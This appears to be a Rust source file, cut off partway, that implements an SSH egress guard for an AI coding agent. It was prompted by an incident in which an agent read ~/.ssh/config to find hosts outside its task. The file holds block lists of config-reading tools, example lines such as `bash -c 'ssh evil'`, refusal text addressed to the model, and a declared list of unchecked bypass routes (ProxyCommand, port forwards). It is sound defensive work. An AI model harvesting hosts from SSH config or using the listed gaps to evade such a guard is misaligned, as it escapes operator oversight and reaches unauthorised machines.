//! The SSH egress guard (#426).
//!
//! Issue #426 reports a lane that reached a host its brief never named: it read `~/.ssh/config`
//! to discover a host alias, then ran read-only commands over SSH on the macOS runner. Reading
//! the file was not an accident of a single command; it was **host discovery**, and the reach
//! that followed was egress to a machine outside the task's scope. A prompt-level instruction
//! ("stay on the machine the task names", `jack-core`'s operating discipline) is necessary but
//! not sufficient, because the model can ignore prose. This module is the **hard guard**: the
//! tool runtime asks it before a call runs, and a refusal is returned to the model as the same
//! denial outcome every other permission refusal uses.
//!
//! ## What is refused
//!
//! 1. `ssh` / `sftp` / `scp` / `rsync` / `ssh-keyscan` to a destination host that is not on the
//!    allowlist. The allowlist is **default-deny** and built from:
//!    - loopback (`localhost`, `127.0.0.1`, `::1`), which is not egress;
//!    - every host named in the operator's own settings `env.JACK_SSH_ALLOW_HOSTS` and in the
//!      inherited [`SSH_ALLOW_HOSTS_ENV`] (`JACK_SSH_ALLOW_HOSTS`, comma/whitespace separated),
//!      the documented operator/brief override. The two are **unioned**, and the settings file is
//!      re-read on every resolution so an edit applies to the next command (#782). A peer
//!      session, a memory entry or tool output cannot widen the list — only files on disk do.
//!
//!      When the file and the variable disagree the two lists are **named once** on a
//!      diagnostic line, so the operator learns the launcher's variable is also in play instead
//!      of failing silently. The union still applies; nothing is dropped (#782).
//!
//!    **No machine is compiled in** ([`DEFAULT_ALLOW_HOSTS`] is empty). Which hosts exist is a
//!    deployment fact, not a product fact, so a literal here goes stale at the first rename and
//!    hands a fresh checkout reach over machines its own operator never chose. Bare, the
//!    allowlist is loopback only and refuses every remote destination — the correct default — and
//!    the refusal names the variable that widens it, so the cure travels with the error.
//! 2. Any command that reads an SSH **config** file: `~/.ssh/config`, `$HOME/.ssh/config`,
//!    `~/.ssh/*config*`, any `*/.ssh/*config*` path (including the `config.d/` include
//!    directory), through a common reader (`grep`/`rg`/`find` included) or an input redirect;
//!    the same rule is applied to the `Read` and `Grep` tools' path. `known_hosts` is deliberately
//!    **not** refused: it carries known keys/hostnames but no `Host` aliases, and this guard's
//!    scope is host discovery from configuration. `ssh` itself is not on the reader list either
//!    (it consumes its config internally; it cannot hand the aliases to the model).
//!
//! The refusal text always contains the exact phrase **"ask the supervisor"**, names the
//! offending host for an egress refusal, and names the allowlist sources consulted. That is
//! what makes the denial actionable instead of a dead end the model retries.
//!
//! ## Parsing scope
//!
//! This is a **syntactic** guard, not a shell parser. It covers the shapes an agent actually
//! writes: `ssh host`, `ssh user@host cmd`, `ssh -p 22 -i key user@host`, `--`, env-assignment
//! prefixes (`FOO=1 ssh host`), the transparent wrappers `env`/`timeout`/`nohup`/`command`/
//! `exec`/`sudo`, `scp src user@host:path` (sources and targets), `rsync -e ssh src host:path`,
//! `ssh://user@host:22`, bracketed IPv6, `ssh -W host:port`, the `-J`/`ProxyJump` jump chain, and
//! a shell's inline `-c` script.
//!
//! ## Heredocs and data among arguments (#779)
//!
//! The guard judges the commands that actually RUN, not text that merely looks like one. A heredoc
//! body is **data**, and is scanned as a command only when the program it is fed to executes it: a
//! shell, `eval`, or `ssh`/`sftp`/`ssh-keyscan` (a remote command). So a `python3 - <<'PY'` that
//! writes documentation quoting an `ssh <host>` example is allowed, while `bash <<EOF` is still
//! inspected. What stays inspected is the argument position of an executor itself —
//! `bash -c 'ssh evil'` and `$(ssh evil)` run their text. A command merely
//! **containing** the string "ssh" (`grep -rn ssh src`, `git log -- scripts/release.sh`) is not a
//! destination and is not refused. An `ssh`/`sftp` invocation whose destination cannot be
//! proven is refused (default deny), except version/help/query invocations that never connect
//! (`ssh -V`, `ssh -h`, `ssh -Q cipher`).
//!
//! **Declared non-coverage:** port-forward targets (`-L`/`-R`/`-D`), `ProxyCommand`, the opaque
//! command strings behind `scp -S` / `rsync -e`, a path assembled at runtime (a loop over `ls`,
//! `xargs`), and destinations hidden in `git`'s own `sshCommand` are not inspected.
//! `-W host:port`, `-J host[,host]`, and
//! `-o ProxyJump=host[,host]` *are* inspected because each is an explicit connection to that
//! host. A different checker must cover those shapes if the model proves it can reach them.
//!
//! ## Clean-room note
//!
//! This is Jack's own design; no behaviour of another implementation was observed. The incident
//! is the observation, and the contract is stated against it.

use std::collections::BTreeSet;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};

use serde_json::Value;

/// The operator/brief override: a comma- or whitespace-separated list of additional allowed
/// hosts. It extends [`DEFAULT_ALLOW_HOSTS`]; it never replaces them.
pub const SSH_ALLOW_HOSTS_ENV: &str = "JACK_SSH_ALLOW_HOSTS";

/// The hosts built into the binary: **none**.
///
/// The list is deliberately empty so the product ships no deployment's machine names — an
/// operator's own hosts belong in [`SSH_ALLOW_HOSTS_ENV`]. It is kept as a constant rather than
/// deleted because it is the built-in half of the allowlist, the seed
/// [`SshPolicy::default_allowlist`] starts from.
pub const DEFAULT_ALLOW_HOSTS: &[&str] = &[];

/// Loopback names: reaching the local machine is not egress.
const LOOPBACK_HOSTS: &[&str] = &["localhost", "127.0.0.1", "::1"];

/// Whether the #782 disagreement notice has already been emitted by this process.
///
/// Once per **process**, not once per resolution: the allowlist is rebuilt before every command,
/// so a per-resolution notice would print on every SSH call until the operator edited a file. One
/// line, on the first resolution that actually sees two different lists, is what the brief asks
/// for. Only a new process resets it, and it is set only when a line is really emitted, so a run
/// with nothing to report does not burn the slot.
static DISAGREEMENT_NOTICED: AtomicBool = AtomicBool::new(false);

/// Whether the #782 unreadable-settings notice has already been emitted by this process.
///
/// A sibling of [`DISAGREEMENT_NOTICED`] rather than a shared flag: an unreadable file and a
/// disagreement are different events and the operator should learn about both. Once per
/// **process** for the same reason — the layer is re-read before every command, so a per-call
/// notice would repeat until the file was fixed.
static SETTINGS_UNREADABLE_NOTICED: AtomicBool = AtomicBool::new(false);

/// Programs whose first operand is a remote destination (ssh-family).
const SSH_PROGRAMS: &[&str] = &["ssh", "sftp"];

/// Programs that carry one or more `[user@]host:path` / URL operands.
const COPY_PROGRAMS: &[&str] = &["scp", "rsync"];

/// `ssh-keyscan` takes bare host operands.
const KEYSCAN_PROGRAM: &str = "ssh-keyscan";

/// Transparent wrappers that run the rest of the segment as the command.
const WRAPPERS: &[&str] = &["env", "timeout", "nohup", "command", "exec", "sudo", "doas"];

/// Shells whose `-c` argument is an inline script this guard must inspect recursively.
const SHELLS: &[&str] = &["bash", "sh", "zsh", "dash", "ksh"];

/// Programs that EXECUTE the text handed to them, so a heredoc body fed to one is still a
/// command to inspect. Shells are in [`SHELLS`]; these are the non-shells (#779).
const HEREDOC_EXECUTORS: &[&str] = &["ssh", "sftp", "ssh-keyscan", "eval"];

/// Programs that read a file named in their arguments. The list follows the issue's contract
/// (`cat`/`less`/`more`/`head`/`tail`/`grep`/`strings`/`awk`/`sed`/`xxd`/`od`/`source`) and adds
/// the obvious file-to-text routes an agent could use instead (`rg`, `find`, `base64`, `dd`,
/// archive tools).
const CONFIG_READERS: &[&str] = &[
    "cat", "less", "more", "head", "tail", "grep", "egrep", "fgrep", "rg", "find", "strings",
    "awk", "gawk", "mawk", "sed", "xxd", "od", "source", ".", "base64", "base32", "dd", "cp",
    "install", "tar", "zip", "gzip", "gunzip", "bzip2", "xz", "nl", "tac", "cut", "sort", "uniq",
    "wc", "file", "stat", "python", "python3", "perl", "ruby", "node", "php", "openssl",
];

/// Short `ssh`/`sftp` options that consume the rest of the token (or the next argument) as a
/// value. `-G`/`-V`/`-h` are flags and are not here.
const SSH_OPTS_WITH_ARG: &[char] = &[
    'b', 'c', 'D', 'E', 'e', 'F', 'I', 'i', 'J', 'L', 'l', 'm', 'O', 'o', 'p', 'Q', 'R', 'S', 'W',
    'w',
];

/// The settings layers for the **current** process: the cwd and the one config home
/// (`$JACK_CONFIG_DIR` when non-empty, else `$HOME/.jack`), resolved through the same
/// [`jack_config::resolve_config_home`] every other config reader uses so the allowlist is read
/// from the files the operator actually edits.
fn process_layers() -> jack_config::SettingsLayers {
    let cwd = std::env::current_dir().unwrap_or_else(|_| PathBuf::from("."));
    let home = std::env::var_os("HOME").map_or_else(|| PathBuf::from("."), PathBuf::from);
    let config_home =
        jack_config::resolve_config_home(std::env::var("JACK_CONFIG_DIR").ok().as_deref(), &home);
    jack_config::SettingsLayers::resolve(&cwd, &config_home)
}

/// The allowlist and its provenance, resolved per call (#782).
///
/// `sources` is human text used in the refusal ("consulted the built-in defaults and
/// `JACK_SSH_ALLOW_HOSTS`"), so the model and the operator can tell which list was applied.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SshPolicy {
    allow: BTreeSet<String>,
    sources: Vec<String>,
}

impl Default for SshPolicy {
    fn default() -> Self {
        Self::default_allowlist()
    }
}

impl SshPolicy {
    /// The built-in defaults: loopback plus [`DEFAULT_ALLOW_HOSTS`] (empty), no environment
    /// override.
    #[must_use]
    pub fn default_allowlist() -> Self {
        let mut allow = BTreeSet::new();
        for host in DEFAULT_ALLOW_HOSTS {
            allow.insert(normalize_host(host));
        }
        for host in LOOPBACK_HOSTS {
            allow.insert(normalize_host(host));
        }
        Self {
            allow,
            sources: vec!["built-in defaults".to_string()],
        }
    }

    /// The policy for this process, re-resolved on **every** call (#782): the built-in defaults,
    /// the operator's own settings `env` and the inherited process environment.
    ///
    /// Re-resolving is the point. The settings layers are read here rather than once at launch, so
    /// an operator edit to `env.JACK_SSH_ALLOW_HOSTS` applies to the next command instead of
    /// needing a restart, and the inherited variable is **unioned** with the settings value rather
    /// than one silently beating the other — a launcher that already exported the variable would
    /// otherwise keep the settings value from ever being seen.
    ///
    /// Only the operator's **own** settings file (`<config-home>/settings.json`) and the inherited
    /// environment contribute. A peer session, a memory entry or tool output cannot widen this list;
    /// they would have to be written into a settings file first.
    ///
    /// The project and local layers (`<cwd>/.jack/`) deliberately do **not** contribute. `.jack/` is
    /// not gitignored beyond `debug/`, so those files arrive with a `git clone` and a cloned repo
    /// would otherwise widen egress for whoever runs Jack inside it. This is narrower than
    /// `egress::resolve_policy`, which reads every layer: the SSH allowlist is the one an operator
    /// reasons about as "my own list", so the trust set here is the operator only.
    #[must_use]
    pub fn from_process() -> Self {
        Self::from_settings_layers(&process_layers())
    }

    /// [`Self::from_process`] over explicit settings layers (pure with respect to cwd/config-home).
    ///
    /// Only the **user** layer is read. `env.{SSH_ALLOW_HOSTS_ENV}` in `<cwd>/.jack/settings.json`
    /// or `settings.local.json` is *not* applied: `.jack/` is not gitignored, so those files arrive
    /// with a `git clone` and an arbitrary repo would otherwise widen egress for whoever runs Jack
    /// in it. Losing them is the fail-closed direction — the built-in floor and the operator's own
    /// list still apply.
    ///
    /// A layer that is absent, unparsable or carries no such key contributes nothing.
    #[must_use]
    pub fn from_settings_layers(layers: &jack_config::SettingsLayers) -> Self {
        let mut settings: Vec<(String, String)> = Vec::new();
        let Ok(Some(value)) = jack_config::read_layer(&layers.user) else {
            // Only a read/parse *failure* is reported; `Ok(None)` is an absent file, which is
            // normal. `read_layer` maps `NotFound` to `Ok(None)` and a parse error to `Err`, so
            // this arm is reached for both and `notice_unreadable` is called for the error only.
            if let Err(err) = jack_config::read_layer(&layers.user) {
                Self::default_allowlist().notice_unreadable(&layers.user, &err);
            }
            return Self::from_parts(
                &settings,
                std::env::var(SSH_ALLOW_HOSTS_ENV).ok().as_deref(),
            );
        };
        let raw = value
            .get("env")
            .and_then(|env| env.get(SSH_ALLOW_HOSTS_ENV))
            .and_then(Value::as_str);
        if let Some(raw) = raw {
            settings.push((format!("`{}` env", layers.user.display()), raw.to_string()));
        }
        Self::from_parts(
            &settings,
            std::env::var(SSH_ALLOW_HOSTS_ENV).ok().as_deref(),
        )
    }

    /// The union of the built-in defaults with every settings contribution and the inherited
    /// environment value — pure with respect to the filesystem, so the rule is tested
    /// without touching it.
    ///
    /// Union, never override, and widen-only: each source can add hosts and none can remove one.
    /// A source is named in `sources` only when it actually contributed a host, so the refusal
    /// text names what widened the list rather than every file that happened to be consulted.
    ///
    /// **When the settings value and the inherited variable disagree, the operator is told once**
    /// (#782). The union is right — neither list is authoritative, so dropping one would
    /// refuse a host the operator meant to allow — but it is *silent*, and silence leaves
    /// the operator who edits `settings.json` believing that file is the whole story while a
    /// launcher's exported variable keeps contributing hosts they cannot see in it. So on the
    /// first resolution that sees two different non-empty lists the two are named side by side
    /// through [`jack_provider::diag`]: a `-!-` notice row in a session, plain stderr headless.
    /// That seam is deliberate — a peer session, a memory entry or tool output cannot
    /// author it, and unlike an [`SshRefusal`] it does not wait for something to be refused
    /// first. The notice fires once per **process** ([`DISAGREEMENT_NOTICED`]); two identical
    /// lists, or one side absent, are not a disagreement and stay silent.
    #[must_use]
    pub fn from_parts(settings: &[(String, String)], inherited: Option<&str>) -> Self {
        let mut policy = Self::default_allowlist();
        for (source, value) in settings {
            policy.absorb(source, value);
        }
        if let Some(value) = inherited {
            policy.absorb(&format!("inherited `{SSH_ALLOW_HOSTS_ENV}`"), value);
        }
        policy.notice_disagreement(settings, inherited);
        policy
    }

    /// Emit the one-time #782 notice when the settings value and the inherited variable name
    /// different non-empty host lists. See [`Self::from_parts`] for why it exists and where it
    /// goes.
    fn notice_disagreement(&self, settings: &[(String, String)], inherited: Option<&str>) {
        let Some(inherited) = inherited else {
            return;
        };
        let settings_hosts: BTreeSet<String> = settings
            .iter()
            .flat_map(|(_, value)| hosts_of(value))
            .collect();
        let inherited_hosts = hosts_of(inherited);
        // One side absent (or both) is not a disagreement: only the list that exists applies,
        // and naming an empty one would read as though something had been overridden.
        if settings_hosts.is_empty() || inherited_hosts.is_empty() {
            return;
        }
        if settings_hosts == inherited_hosts {
            return;
        }
        if DISAGREEMENT_NOTICED.swap(true, Ordering::Relaxed) {
            return;
        }
        let files = settings
            .iter()
            .map(|(source, _)| source.as_str())
            .collect::<Vec<_>>()
            .join(", ");
        jack_provider::diag::emit(&harden_line(&format!(
            "SSH allowlist: {files} and the inherited `{SSH_ALLOW_HOSTS_ENV}` disagree; both are \
             unioned, so nothing is refused that either list allows. The file names `{}`; the \
             variable names `{}`. Put the hosts you want in the file and unset the variable in \
             the launcher, or expect the variable's hosts to keep applying (#782).",
            join_hosts(&settings_hosts),
            join_hosts(&inherited_hosts),
        )));
    }

    /// Tell the operator once per process that their settings file could not be read (#782 F1).
    ///
    /// The fail-closed direction is already right — an unreadable layer contributes nothing and
    /// the built-in floor plus the variable still apply — but it is *silent*, and this is the case
    /// the operator most needs told about: they just hand-edited the file, their hosts vanish, and
    /// every command they expect to work is refused with a reason naming only the other sources.
    /// Nothing in that refusal hints their own file failed to parse.
    ///
    /// `NotFound` is not reported: an absent file is normal and simply the bare default.
    fn notice_unreadable(&self, path: &Path, err: &std::io::Error) {
        if SETTINGS_UNREADABLE_NOTICED.swap(true, Ordering::Relaxed) {
            return;
        }
        jack_provider::diag::emit(&harden_line(&format!(
            "SSH allowlist: `{}` is unreadable: {err}; its SSH hosts are ignored. The built-in \
             defaults and `{SSH_ALLOW_HOSTS_ENV}` still apply, so the list is narrower than the \
             file says until it is fixed (#782).",
            path.display(),
        )));
    }

    /// [`Self::from_process`] over an explicit environment value only.
    #[must_use]
    pub fn from_values(value: Option<&str>) -> Self {
        Self::from_parts(&[], value)
    }

    /// Add the hosts in `value` under `source`, naming that source only if something was added.
    fn absorb(&mut self, source: &str, value: &str) {
        let mut added = false;
        for host in value.split([',', ' ', '\t', '\n']) {
            let host = host.trim();
            if !host.is_empty() {
                added |= self.allow.insert(normalize_host(host));
            }
        }
        if added {
            self.sources.push(source.to_string());
        }
    }

    /// Extend this policy with more hosts (the programmatic form of the environment override).
    #[must_use]
    pub fn with_extra_hosts<I, S>(mut self, hosts: I) -> Self
    where
        I: IntoIterator<Item = S>,
        S: AsRef<str>,
    {
        for host in hosts {
            let host = host.as_ref().trim();
            if !host.is_empty() {
                self.allow.insert(normalize_host(host));
            }
        }
        self
    }

    /// Whether `host` is on the allowlist (loopback included).
    #[must_use]
    pub fn allows(&self, host: &str) -> bool {
        let host = normalize_host(host);
        self.allow.contains(&host)
    }

    /// Check one tool request. `Bash` and `Monitor` are command execution; `Read` is the file
    /// path. Every other tool is out of this guard's scope.
    pub fn check_request(&self, tool: &str, input: &Value) -> Result<(), SshRefusal> {
        match tool {
            "Bash" | "Monitor" => match input.get("command").and_then(Value::as_str) {
                Some(command) => self.check_command(command),
                None => Ok(()),
            },
            "Read" => match input.get("file_path").and_then(Value::as_str) {
                Some(path) => self.check_read_path(path),
                None => Ok(()),
            },
            // `Grep` searches hidden files too (`walk.hidden(false)`), so its search root is a
            // read path; the tool's own workspace scope is a different gate, not this contract.
            "Grep" => match input.get("path").and_then(Value::as_str) {
                Some(path) => self.check_read_path(path),
                None => Ok(()),
            },
            _ => Ok(()),
        }
    }

    /// Check a shell command for an unallowlisted SSH destination and for a read of an SSH config
    /// file. `Ok` means the command may proceed to the ordinary permission engine.
    pub fn check_command(&self, command: &str) -> Result<(), SshRefusal> {
        self.check_command_at_depth(command, 0)
    }

    /// Check a `Read` tool path (or any path a caller wants judged) for SSH-config sensitivity.
    pub fn check_read_path(&self, path: &str) -> Result<(), SshRefusal> {
        if names_ssh_config(path) {
            return Err(SshRefusal::config(path));
        }
        Ok(())
    }

    fn check_command_at_depth(&self, command: &str, depth: usize) -> Result<(), SshRefusal> {
        if depth > 8 {
            return Err(SshRefusal::ambiguous(
                command,
                &self.sources_description(),
                "command substitution nests too deeply to inspect",
            ));
        }
        // A heredoc body is DATA (#779): the tokenizer splits on newlines, so doc text quoting an
        // `ssh <host>` example would otherwise stand on its own "line" and be judged a command.
        // Lift the bodies out first, and inspect only those fed to a program that EXECUTES them.
        // `unterminated` is not needed here: an unterminated body already runs to the end of the
        // command, which is where this inspection stops too.
        let (command, heredocs, _unterminated) = split_heredocs(command);
        for heredoc in heredocs {
            if heredoc.executed {
                self.check_command_at_depth(&heredoc.body, depth + 1)?;
            }
        }
        let command = command.as_str();
        // Command substitution is arbitrary execution this syntactic guard cannot see inside;
        // inspect its body rather than run blind.
        for body in substitution_bodies(command) {
            self.check_command_at_depth(&body, depth + 1)?;
        }
        let tokens = tokenize(command);
        for segment in segments(&tokens) {
            self.check_segment(&segment, command, depth)?;
        }
        Ok(())
    }

    fn check_segment(
        &self,
        segment: &Segment,
        command: &str,
        depth: usize,
    ) -> Result<(), SshRefusal> {
        // 1. Config reads. A reader with the path as an operand, or a plain `<` redirect of it.
        let program = command_index(&segment.words).map(|i| basename(&segment.words[i]));
        let reader = program.is_some_and(|p| CONFIG_READERS.contains(&p));
        for (i, word) in segment.words.iter().enumerate() {
            if names_ssh_config(word) && (reader || segment.input_redirects.contains(&i)) {
                return Err(SshRefusal::config(word));
            }
        }
        // 2. SSH-family egress.
        let Some(index) = command_index(&segment.words) else {
            return Ok(());
        };
        let program = basename(&segment.words[index]);
        let args: Vec<String> = segment.words[index + 1..].to_vec();

        // A shell's inline script (`bash -c 'ssh evil'`) must be inspected as a command.
        if SHELLS.contains(&program) {
            if let Some(script) = inline_script(&args) {
                self.check_command_at_depth(&script, depth + 1)?;
            }
            return Ok(());
        }
        if program == "eval" {
            let script = args.join(" ");
            if !script.is_empty() {
                self.check_command_at_depth(&script, depth + 1)?;
            }
            return Ok(());
        }

        if SSH_PROGRAMS.contains(&program) {
            return self.check_ssh(&args, program, command);
        }
        if KEYSCAN_PROGRAM == program {
            return self.check_keyscan(&args, command);
        }
        if COPY_PROGRAMS.contains(&program) {
            return self.check_copy(&args, program, command);
        }
        Ok(())
    }

    fn check_ssh(&self, args: &[String], program: &str, command: &str) -> Result<(), SshRefusal> {
        // `-J host` / `-o ProxyJump=host` reaches the jump host regardless of the login
        // destination, so every link in the chain is an egress target of its own.
        for host in jump_hosts(args) {
            self.check_host(&host, command)?;
        }
        // `-W host:port` is a direct connection independent of the login destination.
        if let Some(forwarded) = ssh_forward_host(args) {
            self.check_host(&forwarded, command)?;
        }
        match ssh_destination(args) {
            Destination::Host(host) => self.check_host(&host, command),
            Destination::NoneConnects => Ok(()),
            Destination::Ambiguous => Err(SshRefusal::ambiguous(
                command,
                &self.sources_description(),
                &format!("no allowlisted `{program}` destination could be proven"),
            )),
        }
    }

    fn check_keyscan(&self, args: &[String], command: &str) -> Result<(), SshRefusal> {
        let mut saw_host = false;
        let mut i = 0;
        while i < args.len() {
            let arg = &args[i];
            if arg == "--" {
                i += 1;
                continue;
            }
            if arg.starts_with('-') {
                // `-f file`, `-p port`, `-t types`, `-T timeout` consume a value.
                if matches!(arg.as_str(), "-f" | "-p" | "-t" | "-T") {
                    i += 2;
                } else {
                    i += 1;
                }
                continue;
            }
            saw_host = true;
            self.check_host(arg, command)?;
            i += 1;
        }
        if saw_host {
            Ok(())
        } else {
            Err(SshRefusal::ambiguous(
                command,
                &self.sources_description(),
                "no `ssh-keyscan` host could be proven",
            ))
        }
    }

    fn check_copy(&self, args: &[String], program: &str, command: &str) -> Result<(), SshRefusal> {
        // `scp -J host` reaches the jump host even though it is not one of the copy operands.
        for host in jump_hosts(args) {
            self.check_host(&host, command)?;
        }
        let mut i = 0;
        while i < args.len() {
            let arg = &args[i];
            if arg == "--" {
                i += 1;
                continue;
            }
            if arg.starts_with('-') {
                if copy_option_takes_value(program, arg) {
                    i += 2;
                } else {
                    i += 1;
                }
                continue;
            }
            if let Some(host) = remote_host_of_spec(arg) {
                self.check_host(&host, command)?;
            }
            i += 1;
        }
        // No remote operand = a local copy; there is no egress to judge.
        Ok(())
    }

    fn check_host(&self, host: &str, command: &str) -> Result<(), SshRefusal> {
        if self.allows(host) {
            Ok(())
        } else {
            Err(SshRefusal::host(host, command, &self.sources_description()))
        }
    }

    fn sources_description(&self) -> String {
        // `default_allowlist` always seeds `sources` with "built-in defaults", so this is never
        // empty; the arm is kept for a policy assembled without that seeding.
        match self.sources.as_slice() {
            [] => "the built-in defaults".to_string(),
            [one] => one.clone(),
            [first, second] => format!("{first} and {second}"),
            _ => {
                let (last, rest) = self.sources.split_last().expect("non-empty");
                format!("{}, and {last}", rest.join(", "))
            }
        }
    }
}

/// Why a request was refused. The reason is fed back to the model verbatim.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SshRefusal {
    reason: String,
}

impl SshRefusal {
    /// The user- and model-facing explanation.
    #[must_use]
    pub fn reason(&self) -> &str {
        &self.reason
    }

    fn host(host: &str, command: &str, sources: &str) -> Self {
        // The cure travels with the error: the refusal names the variable that widens the list,
        // because with no host compiled in a bare policy refuses every remote destination.
        Self {
            reason: format!(
                "Blocked by the SSH egress guard: destination host `{host}` is not on the \
                 allowlist (consulted {sources}). Do not retry with another host, alias, \
                 spelling, or tool — ask the supervisor to authorise `{host}` and add it to the \
                 allowlist (`{env}` takes a comma-separated host list) before reaching it. \
                 Command: {command:?}",
                env = SSH_ALLOW_HOSTS_ENV
            ),
        }
    }

    fn config(path: &str) -> Self {
        Self {
            reason: format!(
                "Blocked by the SSH egress guard: `{path}` is an SSH configuration file. \
                 Reading it to discover hostnames is forbidden — a lane must never harvest hosts \
                 from SSH config. Do not try another path or spelling — ask the supervisor which \
                 hosts are authorised."
            ),
        }
    }

    fn ambiguous(command: &str, sources: &str, why: &str) -> Self {
        Self {
            reason: format!(
                "Blocked by the SSH egress guard: {why} (consulted {sources}). Denying by \
                 default. If this `ssh` is DATA (text being written into a file, a note or a \
                 commit message) rather than a command that runs, the host need not be reachable \
                 and the call is safe to re-issue with the text reformatted; otherwise ask the \
                 supervisor which host the command is meant to reach. Command: {command:?}"
            ),
        }
    }
}

impl std::fmt::Display for SshRefusal {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.reason)
    }
}

/// One pipeline/sequence segment: its words plus the indexes of input-redirect targets.
#[derive(Debug, Default)]
struct Segment {
    words: Vec<String>,
    input_redirects: BTreeSet<usize>,
    /// #575 shape 2, security delta review of #609 (HIGH): the targets of `>` / `>>` redirects.
    /// The shell opens them LOCALLY before the command runs, so they are never part of an ssh
    /// remote command text — and they are kept OUT of `words` so no caller (the ssh egress guard,
    /// the wrapper skipper) ever reads them as command operands.
    output_redirects: Vec<String>,
}

#[derive(Debug, PartialEq, Eq)]
enum Token {
    Word(String),
    Separator(SepKind),
    InRedirect,
    OutRedirect,
}

/// How one command segment is separated from the next (#876 token judge).
///
/// [`tokenize`] used to collapse `\n`, `;`, `|` and `&` into ONE separator, which is all the
/// program list needed. The token judge has to walk the line with a working directory, so the kind
/// is what tells it whether the next segment inherits that directory.
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub(crate) enum SepKind {
    /// `&&`, `;`, newline: the right-hand segment runs after the left one, in the same shell.
    Sequence,
    /// `|`: both sides run at once, in the SAME directory.
    Pipeline,
    /// A lone `&`: the left side is backgrounded, so what it does to the shell is unknown.
    Background,
    /// `||`: the right side may run with the left side's directory change never applied.
    Alternative,
}

/// The program basename of every command segment `command` runs, each shell's inline script and
/// every command substitution included (#379).
///
/// This is the *program list* only — no host, no allowlist, no verdict. The egress origin gate
/// ([`crate::EgressOriginEngine`]) asks it "does this command run a network client", so it reuses
/// the one tokenizer in the tree rather than inventing a second, weaker one: quotes are stripped
/// before the program is read (the shell would strip them too), a wrapper (`env`, `timeout`,
/// `sudo`) is skipped by `command_index` exactly as it is for the ssh check below, and a
/// `bash -c '<script>'` or `eval '<script>'` is inspected as a command of its own — otherwise
/// wrapping a `curl` in a shell would be a one-word bypass of the gate.
///
/// The depth bound is the same 8 as [`SshPolicy::check_command_at_depth`]: past it the text is
/// not inspected, and the caller has nothing to ask about.
pub(crate) fn command_programs(command: &str) -> Vec<String> {
    let mut programs = Vec::new();
    collect_command_programs(command, 0, &mut programs);
    programs
}

fn collect_command_programs(command: &str, depth: usize, out: &mut Vec<String>) {
    if depth > 8 {
        return;
    }
    // Command substitution is arbitrary execution: inspect its body as a command too.
    for body in substitution_bodies(command) {
        collect_command_programs(&body, depth + 1, out);
    }
    for segment in segments(&tokenize(command)) {
        let Some(index) = command_index(&segment.words) else {
            continue;
        };
        let program = basename(&segment.words[index]);
        out.push(program.to_string());
        let args: Vec<String> = segment.words[index + 1..].to_vec();
        if SHELLS.contains(&program) {
            if let Some(script) = inline_script(&args) {
                collect_command_programs(&script, depth + 1, out);
            }
        } else if program == "eval" {
            let script = args.join(" ");
            if !script.is_empty() {
                collect_command_programs(&script, depth + 1, out);
            }
        }
    }
}

/// Split a command into segments on unquoted `;`, `&`, `|`, and newline. Quotes and backslash
/// escapes are removed (the shell would remove them before running the command); redirects are
/// lifted out so a target is never mistaken for an operand.
fn tokenize(command: &str) -> Vec<Token> {
    let mut tokens = Vec::new();
    let mut word = String::new();
    let mut have_word = false;
    let mut quote: Option<char> = None;
    let mut chars = command.chars().peekable();

    while let Some(c) = chars.next() {
        if let Some(open) = quote {
            if open == '\'' {
                if c == '\'' {
                    quote = None;
                } else {
                    word.push(c);
                }
            } else {
                match c {
                    '\\' => {
                        if let Some(next) = chars.next() {
                            word.push(next);
                        }
                    }
                    '"' => quote = None,
                    _ => word.push(c),
                }
            }
            have_word = true;
            continue;
        }
        match c {
            '\'' | '"' => {
                quote = Some(c);
                have_word = true;
            }
            '\\' => {
                if let Some(next) = chars.next() {
                    word.push(next);
                    have_word = true;
                }
            }
            ' ' | '\t' | '\r' => flush(&mut tokens, &mut word, &mut have_word),
            '\n' | ';' => {
                flush(&mut tokens, &mut word, &mut have_word);
                tokens.push(Token::Separator(SepKind::Sequence));
            }
            '|' => {
                flush(&mut tokens, &mut word, &mut have_word);
                // `||` is an alternative; a single `|` is a pipeline. Either way the `|` is consumed.
                let kind = if chars.peek() == Some(&'|') {
                    chars.next();
                    SepKind::Alternative
                } else {
                    SepKind::Pipeline
                };
                tokens.push(Token::Separator(kind));
            }
            '&' => {
                flush(&mut tokens, &mut word, &mut have_word);
                // `&&` sequences; a lone `&` backgrounds the left side.
                let kind = if chars.peek() == Some(&'&') {
                    chars.next();
                    SepKind::Sequence
                } else {
                    SepKind::Background
                };
                tokens.push(Token::Separator(kind));
            }
            '<' => {
                strip_fd_number(&mut word, &mut have_word);
                flush(&mut tokens, &mut word, &mut have_word);
                tokens.push(Token::InRedirect);
            }
            '>' => {
                strip_fd_number(&mut word, &mut have_word);
                flush(&mut tokens, &mut word, &mut have_word);
                if chars.peek() == Some(&'>') {
                    chars.next();
                }
                // #623: zsh's CLOBBER spellings `>!` / `>>!` (and the POSIX noclobber override
                // `>|`) are redirect operators, not `>` followed by a word. Without this the `!`
                // fell through to a `Word`, so the target after it became an ordinary segment
                // word and landed in the REMOTE text of `ssh host 'cat ~/secret' >! ~/secret`
                // instead of `output_redirects` — and the shell opens it LOCALLY. `2>!` / `3>!`
                // need no extra code: `strip_fd_number` already drops the fd.
                if matches!(chars.peek(), Some(&'!') | Some(&'|')) {
                    chars.next();
                }
                tokens.push(Token::OutRedirect);
            }
            _ => {
                word.push(c);
                have_word = true;
            }
        }
    }
    flush(&mut tokens, &mut word, &mut have_word);
    tokens
}

fn flush(tokens: &mut Vec<Token>, word: &mut String, have_word: &mut bool) {
    if *have_word {
        tokens.push(Token::Word(std::mem::take(word)));
        *have_word = false;
    }
}

/// Drop a file-descriptor number attached to a redirect (`2>`, `12<`); a word of digits only is
/// an fd, while `foo2>` keeps `foo2`.
fn strip_fd_number(word: &mut String, have_word: &mut bool) {
    if *have_word && !word.is_empty() && word.chars().all(|c| c.is_ascii_digit()) {
        word.clear();
        *have_word = false;
    }
}

/// Group tokens into command segments.
fn segments(tokens: &[Token]) -> Vec<Segment> {
    let mut result: Vec<Segment> = Vec::new();
    let mut current = Segment::default();
    let mut i = 0;
    while i < tokens.len() {
        match &tokens[i] {
            Token::Word(word) => current.words.push(word.clone()),
            Token::Separator(_) => {
                if !current.words.is_empty() || !current.output_redirects.is_empty() {
